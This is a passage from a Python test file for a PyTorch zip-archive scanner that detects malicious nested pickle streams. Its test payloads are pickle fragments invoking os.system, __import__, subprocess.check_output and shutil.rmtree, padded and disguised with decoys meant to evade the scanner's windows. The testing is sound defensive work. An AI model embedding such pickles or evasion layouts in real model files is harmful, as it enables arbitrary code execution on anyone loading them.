    probe_bytes = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    outer_size = probe_bytes * outer_windows + 16
    outer_start = len(decoys)
    outer_end = outer_start + 5 + outer_size
    fake_start = outer_end - 8192
    fake_size = 2 * probe_bytes
    fake_end = fake_start + 5 + fake_size
    value = bytearray(b"!" * (fake_end + 9001))
    value[:outer_start] = decoys
    value[outer_start : outer_start + 5] = b"\x8b" + outer_size.to_bytes(4, "little")
    value[outer_end] = ord(".")
    value[fake_start : fake_start + 5] = b"\x8b" + fake_size.to_bytes(4, "little")
    value[fake_end] = ord(".")
    live_start = outer_end + probe_bytes + 32
    payload = b"cbuiltins\n__import__\n." if hidden_pickle else b"!builtins\n__import__\n."
    value[live_start : live_start + len(payload)] = payload

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(bytes(value)) is hidden_pickle
    result = _scan_referenced_float_storage_blob(tmp_path, "overlapping-long.pt", b"X\xff\xff\xff\x7f" + value)

    if hidden_pickle:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("marker", [b"h", b"j", b"g"])
def test_pytorch_zip_memo_get_noise_without_definitions_skips_span_recovery(
    monkeypatch: pytest.MonkeyPatch, marker: bytes
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_enclosing_pickle_literal_span

    def counted_span(
        value: bytes,
        offset: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> tuple[int, int, int] | None:
        nonlocal calls
        calls += 1
        return original(
            value,
            offset,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_enclosing_pickle_literal_span", staticmethod(counted_span))
    value = b"!" + marker * 4096

    assert PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, 1, [64]) is False
    assert calls <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES


@pytest.mark.parametrize(
    ("module_name", "symbol_name"),
    [("builtins", "__import__"), ("subprocess", "check_output"), ("shutil", "rmtree"), ("qhjr", "qhrj")],
)
@pytest.mark.parametrize("later_window", [False, True])
def test_pytorch_zip_memo_operand_masking_preserves_global_names(
    module_name: str, symbol_name: str, later_window: bool
) -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    padding = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES if later_window else 0)
    payload = f"c{module_name}\n{symbol_name}\n.".encode()

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(decoys + padding + payload) is True


@pytest.mark.parametrize("marker", [b"P", b"c"])
def test_pytorch_zip_literal_marker_search_work_is_linear(marker: bytes) -> None:
    class CountingBytes(bytes):
        search_bytes = 0

        def find(self, sub: Any, start: Any = 0, end: Any = None) -> int:
            stop = len(self) if end is None else end
            type(self).search_bytes += max(0, stop - start)
            return super().find(sub, start, stop)

    payload = marker * pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    if marker == b"P":
        value = CountingBytes(_pickle_binbytes(payload))
        span = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0)
        assert span is not None
        assert PyTorchZipScanner._raw_nested_literal_span_has_overlapping_persid_stream(value, span) is False
        positive_payload = payload + b"Q\x82\x01."
        positive_literal = _pickle_binbytes(positive_payload)
        positive_span = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(positive_literal, 0)
        assert positive_span is not None
        assert PyTorchZipScanner._raw_nested_literal_span_has_overlapping_persid_stream(positive_literal, positive_span)
    else:
        value = CountingBytes(payload)
        assert PyTorchZipScanner._raw_nested_window_has_literal_security_stream(value, 0, len(value)) is False
    assert CountingBytes.search_bytes <= len(value) * 64


def test_pytorch_zip_raw_nested_literal_bounds_dense_persid_candidates(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_persistent_id_candidate_should_scan

    def counted_should_scan(candidate: bytes, candidate_is_prefix: bool) -> bool:
        nonlocal calls
        calls += 1
        return original(candidate, candidate_is_prefix)

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_raw_nested_persistent_id_candidate_should_scan",
        staticmethod(counted_should_scan),
    )

    dense_payload = b"Q" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES * 2)
    dense_literal = b"B" + len(dense_payload).to_bytes(4, "little") + dense_payload + b"."
    dense_span = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(dense_literal, 0)
    positive_payload = b"Qcos\nsystem\n)R."
    positive_literal = b"B" + len(positive_payload).to_bytes(4, "little") + positive_payload + b"."
    positive_span = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(positive_literal, 0)

    assert dense_span is not None
    assert positive_span is not None
    assert PyTorchZipScanner._raw_nested_literal_span_has_overlapping_persid_stream(dense_literal, dense_span) is False
    assert calls <= 2
    assert (
        PyTorchZipScanner._raw_nested_literal_span_has_overlapping_persid_stream(positive_literal, positive_span)
        is True
    )


def test_pytorch_zip_raw_nested_literal_advances_past_clean_binary_candidate() -> None:
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(b"\x80\x04N.") is False
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            b"\x80\x04N.",
            sample_is_prefix=False,
        )
        is False
    )


def test_pytorch_zip_raw_nested_literal_reprocesses_following_security_opcode() -> None:
    payload = b"T\x01\x00\x00\x00xcos\nsystem\n)R."
    near_match = payload.replace(b"c", b"!", 1)

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(payload) is True
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(near_match) is False


def test_pytorch_zip_raw_nested_later_windows_inspect_literal_payloads_before_masking() -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    padding = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 32)
    nested_payload = b"\x8c\x02os\x8c\x06system\x93)R."
    nested_literal = b"B" + len(nested_payload).to_bytes(4, "little") + nested_payload + b"."
    near_match_payload = b"\x8c\x02os\x8c\x06system."
    near_match_literal = b"B" + len(near_match_payload).to_bytes(4, "little") + near_match_payload + b"."

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal(
            decoys + padding + nested_literal,
            parse_budget_remaining=[pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
            search_start=0,
        )
        is True
    )
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal(
            decoys + padding + near_match_literal,
            parse_budget_remaining=[pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
            search_start=0,
        )
        is False
    )


def test_pytorch_zip_raw_nested_inst_context_ignores_literal_mark_before_valid_opcode() -> None:
    candidate_bytes = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    inert_literal_prefix = b"C\x01(0N."
    benign_value = inert_literal_prefix + (b"!" * (candidate_bytes + 16)) + b"ishutil\nrmtree\n"
    live_mark_value = b"(" + inert_literal_prefix.replace(b"(", b"!", 1)
    live_mark_value += (b"!" * (candidate_bytes + 16)) + b"ishutil\nrmtree\n"

    assert (
        PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(
            benign_value,
            0,
            len(benign_value),
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )
    assert (
        PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(
            live_mark_value,
            0,
            len(live_mark_value),
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is True
    )


def test_pytorch_zip_proto0_memo_keys_canonicalize_zero_padded_get() -> None:
    prefix = b"S'a'\np00\n"

    assert PyTorchZipScanner._parsed_prefix_memo_keys(prefix) == {"0"}
    assert PyTorchZipScanner._memo_get_key_at(b"g00\n", 0) == ("0", False)


@pytest.mark.parametrize(
    ("explicit_definitions", "get_key", "security_signal"),
    [(b"p0\n", 1, True), (b"p9\n", 1, True), (b"p0\np0\n", 1, True), (b"p0\np9\n", 2, True), (b"", 1, False)],
)
@pytest.mark.parametrize("windows", [1, 3])
def test_pytorch_zip_memoize_cardinality_survives_fallback_windows(
    tmp_path: Path, explicit_definitions: bytes, get_key: int, security_signal: bool, windows: int
) -> None:
    decoys = b"c\xff" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    gap = b"N0" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES * windows // 2 + 17)
    operand_gap = b"N0" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES // 2 + 17)
    stream = b"S'mod'\n" + explicit_definitions + gap + b"S'run'\n" + operand_gap
    stream += b"\x940g" + str(get_key).encode() + b"\n\x93)R."
    value = decoys + stream

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, len(decoys), [64])
        is security_signal
    )
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, search_start=len(decoys)
        )
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "memoize-windows.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize(("get_key", "security_signal"), [(2, True), (3, False)])
def test_pytorch_zip_memoize_overlap_does_not_count_definitions_twice(get_key: int, security_signal: bool) -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    stream = b"S'mod'\np0\n"
    stream += b"N0" * ((60_000 - len(stream)) // 2)
    stream += b"S'noop'\n\x940"
    stream += b"N0" * ((90_000 - len(stream)) // 2)
    stream += b"S'run'\n" + b"N0" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES // 2 + 17)
    stream += b"\x940g" + str(get_key).encode() + b"\n\x93)R."
    value = decoys + stream

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, len(decoys), [64])
        is security_signal
    )
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, search_start=len(decoys)
        )
        is security_signal
    )


def test_pytorch_zip_proto4_memoize_keys_follow_occupied_memo_entries() -> None:
    prefix = b"".join(b"\x8c\x01xq" + bytes([index]) for index in range(10))
    prefix += b"\x8c\x02os\x94\x8c\x06system\x94\x8c\x04true\x94"

    assert {"10", "11", "12"}.issubset(PyTorchZipScanner._parsed_prefix_memo_keys(prefix))


def test_pytorch_zip_proto_memo_keys_preserve_in_place_batch_depth() -> None:
    valid_list_memo = b"](" + b"K\x01" + b"e" + b"q\x00"
    invalid_popped_list_memo = b"](" + b"K\x01" + b"e0q\x00"

    assert PyTorchZipScanner._parsed_prefix_memo_keys(valid_list_memo) == {"0"}
    assert PyTorchZipScanner._parsed_prefix_memo_keys(invalid_popped_list_memo) == set()


def test_pytorch_zip_proto_memo_keys_pop_mark_preserves_underlying_value() -> None:
    valid_mark_pop_memo = b"S'safe_module'\n(0p0\n"
    invalid_nested_mark_pop_memo = b"S'safe_module'\n((0p0\n"
    invalid_value_pop_memo = b"S'safe_module'\n0p0\n"

    assert PyTorchZipScanner._parsed_prefix_memo_keys(valid_mark_pop_memo) == {"0"}
    assert PyTorchZipScanner._parsed_prefix_memo_keys(invalid_nested_mark_pop_memo) == set()
    assert PyTorchZipScanner._parsed_prefix_memo_keys(invalid_value_pop_memo) == set()


def test_pytorch_zip_proto_memo_alt_start_parsing_is_window_bounded(monkeypatch: pytest.MonkeyPatch) -> None:
    original = PyTorchZipScanner._parsed_prefix_memo_key_offsets_from_start
    lengths: list[int] = []

    def counted_parse(prefix: bytes, *, initial_memo_keys: frozenset[str] = frozenset()) -> dict[str, int]:
        lengths.append(len(prefix))
        return original(prefix, initial_memo_keys=initial_memo_keys)

    monkeypatch.setattr(PyTorchZipScanner, "_parsed_prefix_memo_key_offsets_from_start", staticmethod(counted_parse))

    long_probe_bytes = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    prefix = b"!p" + (b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 4))
    prefix += b"!" * (long_probe_bytes * 3)

    assert PyTorchZipScanner._parsed_prefix_memo_keys(prefix) == set()
    assert lengths
    assert max(lengths[1:], default=0) <= long_probe_bytes


@pytest.mark.parametrize("definitions_first", [False, True])
def test_pytorch_zip_post_budget_memo_scan_requires_definitions_before_get(definitions_first: bool) -> None:
    definitions = b"S'os'\np0\nS'system'\np1\n"
    reference = b"g0\ng1\n\x93."
    value = b"!" + (definitions + reference if definitions_first else reference + definitions)

    assert PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, 1, [64]) is definitions_first


def test_pytorch_zip_post_budget_memo_scan_ignores_definitions_inside_spanning_literal() -> None:
    literal_payload = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 32)
    literal_payload += b"S'os'\np0\nS'system'\np1\n"
    value = b"!B" + len(literal_payload).to_bytes(4, "little") + literal_payload + b".g0\ng1\n\x93."

    assert PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, 1, [64]) is False


def test_pytorch_zip_prior_memo_scan_deduplicates_overlapping_get_offsets() -> None:
    memo_prefix = b"\x8c\x02osq\x00\x8c\x06systemq\x01\x8c\x04trueq\x02"
    long_probe_bytes = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    candidate_bytes = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    step = long_probe_bytes - candidate_bytes + 1
    search_start = len(memo_prefix)
    overlap_start = search_start + step
    value = bytearray(b"!" * (search_start + step + long_probe_bytes + 100))
    value[:search_start] = memo_prefix
    for index in range(33):
        offset = overlap_start + (index * 2)
        value[offset : offset + 2] = b"h\xff"

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            bytes(value),
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )


def test_pytorch_zip_prior_memo_lookahead_ignores_stack_opcode_bytes_inside_literal() -> None:
    memo_prefix = b"\x8c\x02osq\x00\x8c\x06systemq\x01\x8c\x04trueq\x02"
    candidate_bytes = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    literal_payload = (b"!" * (candidate_bytes + 16)) + b"\x93" + (b"!" * 16)
    literal = b"B" + len(literal_payload).to_bytes(4, "little") + literal_payload + b"."
    search_start = len(memo_prefix)
    benign_value = memo_prefix + b"g0\n" + literal
    positive_value = memo_prefix + b"g0\n" + (b"!" * (candidate_bytes + 16)) + b"\x93"

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            benign_value,
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )
    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            positive_value,
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is True
    )


def test_pytorch_zip_structural_fallback_bounds_binary_opcode_candidates(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def no_binary_signal(
        _candidate: bytes,
        *,
        candidate_is_prefix: bool,
        nested_literal_depth: int = 0,
        work_budget_remaining: list[int] | None = None,
    ) -> bool:
        assert nested_literal_depth == 1
        return False

    no_binary_signal_mock = create_autospec(no_binary_signal, side_effect=no_binary_signal)

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_raw_nested_binary_candidate_should_scan",
        staticmethod(no_binary_signal_mock),
    )

    value = b"\x8c\x00" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 10)

    assert PyTorchZipScanner._raw_nested_security_pickle_candidate_has_structural_signal(value) is True
    assert no_binary_signal_mock.call_count == pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES


def test_pytorch_zip_structural_fallback_bounds_proto0_inst_mark_candidates(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0

    def no_proto0_signal(_candidate: bytes) -> bool:
        nonlocal calls
        calls += 1
        return False

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_has_security_relevant_pickle_opcode",
        staticmethod(no_proto0_signal),
    )

    value = b"(" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 10)
    value += b"imodule\nname\n"

    assert PyTorchZipScanner._raw_nested_security_pickle_candidate_has_structural_signal(value) is True
    assert calls == pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES


def test_pytorch_zip_structural_fallback_advances_after_malformed_proto0_inst_name(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_proto0_name_end

    def counted_name_end(
        value: bytes,
        offset: int,
        limit: int,
        *,
        work_budget_remaining: list[int] | None = None,
        inst_name_validation: pytorch_zip_scanner_module._InstNameValidation | None = None,
        global_name_inspection: pytorch_zip_scanner_module._GlobalNameInspection | None = None,
    ) -> tuple[int | None, int, bool]:
        nonlocal calls
        calls += 1
        return original(
            value,
            offset,
            limit,
            work_budget_remaining=work_budget_remaining,
            inst_name_validation=inst_name_validation,
            global_name_inspection=global_name_inspection,
        )

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_raw_nested_proto0_name_end",
        staticmethod(counted_name_end),
    )

    assert PyTorchZipScanner._raw_nested_security_pickle_candidate_has_structural_signal(b"i" * 128) is False
    assert calls == 1


def test_pytorch_zip_prior_window_inst_name_parse_is_window_bounded(monkeypatch: pytest.MonkeyPatch) -> None:
    parse_budget_remaining = [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES]
    spans: list[int] = []
    original = PyTorchZipScanner._raw_nested_proto0_name_end

    def counted_name_end(
        value: bytes,
        offset: int,
        limit: int,
        *,
        work_budget_remaining: list[int] | None = None,
        inst_name_validation: pytorch_zip_scanner_module._InstNameValidation | None = None,
        global_name_inspection: pytorch_zip_scanner_module._GlobalNameInspection | None = None,
    ) -> tuple[int | None, int, bool]:
        spans.append(limit - offset)
        return original(
            value,
            offset,
            limit,
            work_budget_remaining=work_budget_remaining,
            inst_name_validation=inst_name_validation,
            global_name_inspection=global_name_inspection,
        )

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_raw_nested_proto0_name_end",
        staticmethod(counted_name_end),
    )

    window_end = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    value = b"x" * 64 + b"i" * (window_end * 4)

    assert (
        PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(
            value,
            0,
            window_end,
            parse_budget_remaining,
        )
        is False
    )
    assert spans
    assert max(spans) <= window_end
    assert parse_budget_remaining == [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES - 1]


def test_pytorch_zip_proto0_inst_context_ignores_mark_inside_literal() -> None:
    candidate_bytes = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    literal_mark = b"C\x01(."
    invalid_inst_tail = (b"!" * (candidate_bytes + 16)) + b"ishutil\nrmtree\n"
    benign_value = literal_mark + invalid_inst_tail
    positive_value = b"(" + invalid_inst_tail

    assert (
        PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(
            benign_value,
            0,
            len(benign_value),
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )
    assert (
        PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(
            positive_value,
            0,
            len(positive_value),
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is True
    )


def test_pytorch_zip_raw_nested_proto0_string_boundaries_hide_literal_persid_noise() -> None:
    long_noise = b"!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES + 32)
    benign_string = b"S'" + long_noise + b"Pnot-a-persid" + long_noise + b"'\n."
    benign_unicode = b"V" + long_noise + b"Pnot-a-persid" + long_noise + b"\n."
    positive_persid = b"S'benign'\nPstorage-key\n."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(benign_string) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(benign_unicode) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(positive_persid) is True


def test_pytorch_zip_raw_nested_proto0_string_long_terminated_literal_span() -> None:
    long_noise = b"!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES * 2)
    benign_string = b"S'" + long_noise + b"Pnot-a-persid" + long_noise + b"'\n."
    benign_unicode = b"V" + long_noise + b"Pnot-a-persid" + long_noise + b"\n."
    positive_persid = b"S'benign'\nPstorage-key\n."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(benign_string) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(benign_unicode) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(positive_persid) is True


def test_pytorch_zip_raw_nested_proto0_string_boundary_newline_literal_span() -> None:
    persid_noise = b"Pnot-a-persid"
    prefix = b"!" * 128
    suffix = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES - len(prefix) - len(persid_noise))
    literal_body = prefix + persid_noise + suffix
    benign_string = b"S'" + literal_body[:-1] + b"'\n."
    benign_unicode = b"V" + literal_body + b"\n."
    positive_persid = b"S'benign'\nPstorage-key\n."

    assert len(literal_body) == pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(benign_string) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(benign_unicode) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(positive_persid) is True


def test_pytorch_zip_proto0_string_enclosing_span_recovery() -> None:
    value = b"S'" + (b"!" * 128) + b"Pnot-a-persid" + (b"!" * 128) + b"'\n."
    offset = value.index(b"P")

    span = PyTorchZipScanner._raw_nested_enclosing_pickle_literal_span(value, offset)

    assert span is not None
    assert span[1] < offset < span[2]


def test_pytorch_zip_proto0_unterminated_string_span_search_is_bounded() -> None:
    value = b"S'" + (b"!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES + 32))

    assert PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0) is None


def test_pytorch_zip_proto0_unterminated_string_window_search_is_bounded(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at

    def counted_span(
        value: bytes,
        literal_opcode_start: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> tuple[int, int, int] | None:
        nonlocal calls
        calls += 1
        return original(
            value,
            literal_opcode_start,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_span_starting_at", staticmethod(counted_span))

    value = (b"S'!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES * 4)) + b"!" * 1024

    assert PyTorchZipScanner._raw_nested_window_has_literal_security_stream(value, 0, len(value)) is False
    assert calls == 1


def test_pytorch_zip_prior_mark_search_skips_literal_spans() -> None:
    literal_payload = b"(" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 32)
    literal = b"B" + len(literal_payload).to_bytes(4, "little") + literal_payload + b"."
    live_mark_offset = len(literal)
    value = literal + b"(tail"

    assert PyTorchZipScanner._raw_nested_prior_mark_outside_literal(literal, 0, len(literal)) == -1
    assert PyTorchZipScanner._raw_nested_prior_mark_outside_literal(value, 0, len(value)) == live_mark_offset


def test_pytorch_zip_literal_window_span_recovery_budget_bounds_invalid_headers(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_enclosing_pickle_literal_span

    def counted_span(
        value: bytes,
        offset: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> tuple[int, int, int] | None:
        nonlocal calls
        calls += 1
        return original(
            value,
            offset,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_enclosing_pickle_literal_span", staticmethod(counted_span))

    invalid_headers = b"B" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 8)

    assert (
        PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            invalid_headers,
            0,
            len(invalid_headers),
        )
        is True
    )
    assert calls <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES


def test_pytorch_zip_literal_payload_masking_bounds_span_recovery(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_enclosing_pickle_literal_span

    def counted_span(
        value: bytes,
        offset: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        cross_boundary_security_found: list[bool] | None = None,
        operand_probe_bounds: list[int] | None = None,
    ) -> tuple[int, int, int] | None:
        nonlocal calls
        calls += 1
        return original(
            value,
            offset,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            cross_boundary_security_found=cross_boundary_security_found,
            operand_probe_bounds=operand_probe_bounds,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_enclosing_pickle_literal_span", staticmethod(counted_span))

    c_rich = b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1024)

    PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(c_rich, 0, len(c_rich))

    assert calls <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES


@pytest.mark.parametrize("mode", ["literal", "mask", "prefix"])
def test_pytorch_zip_literal_helpers_bound_repeated_proto0_name_searches(
    monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_proto0_name_operand_span

    def counted_name_span(
        value: bytes, offset: int, *, work_budget_remaining: list[int] | None = None
    ) -> tuple[int, int, int] | None:
        nonlocal calls
        calls += 1
        return original(value, offset, work_budget_remaining=work_budget_remaining)

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_proto0_name_operand_span", staticmethod(counted_name_span))
    noise = b"ci" * 2048

    if mode == "literal":
        assert PyTorchZipScanner._raw_nested_window_has_literal_security_stream(noise, 0, len(noise)) is False
    elif mode == "mask":
        assert PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(noise, 0, len(noise)) == noise
    else:
        assert PyTorchZipScanner._raw_nested_enclosing_pickle_literal_span(noise, len(noise) - 1) == (0, 1, len(noise))
    assert calls <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 2

    payload = b"cos\nsystem\n)R."
    literal = b"T" + len(payload).to_bytes(4, "little") + payload + b"."
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(noise + literal) is True


def test_pytorch_zip_literal_payload_masking_keeps_direct_spans_after_recovery_budget() -> None:
    decoys = b"X\xff\xff\xff\x7f" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    literal_payload = b"cos\nsystem\n)R"
    literal = b"T" + len(literal_payload).to_bytes(4, "little") + literal_payload + b"."

    masked = PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(
        decoys + literal,
        0,
        len(decoys + literal),
    )

    assert b"cos\nsystem" not in masked


def test_pytorch_zip_literal_window_reuses_recursive_literal_span_coverage(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    original = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle

    def counted_literal_scan(
        value: bytes,
        *,
        fail_closed_on_candidate_budget: bool = True,
        nested_literal_depth: int = 0,
        search_end: int | None = None,
        initial_candidate_offset: int | None = None,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
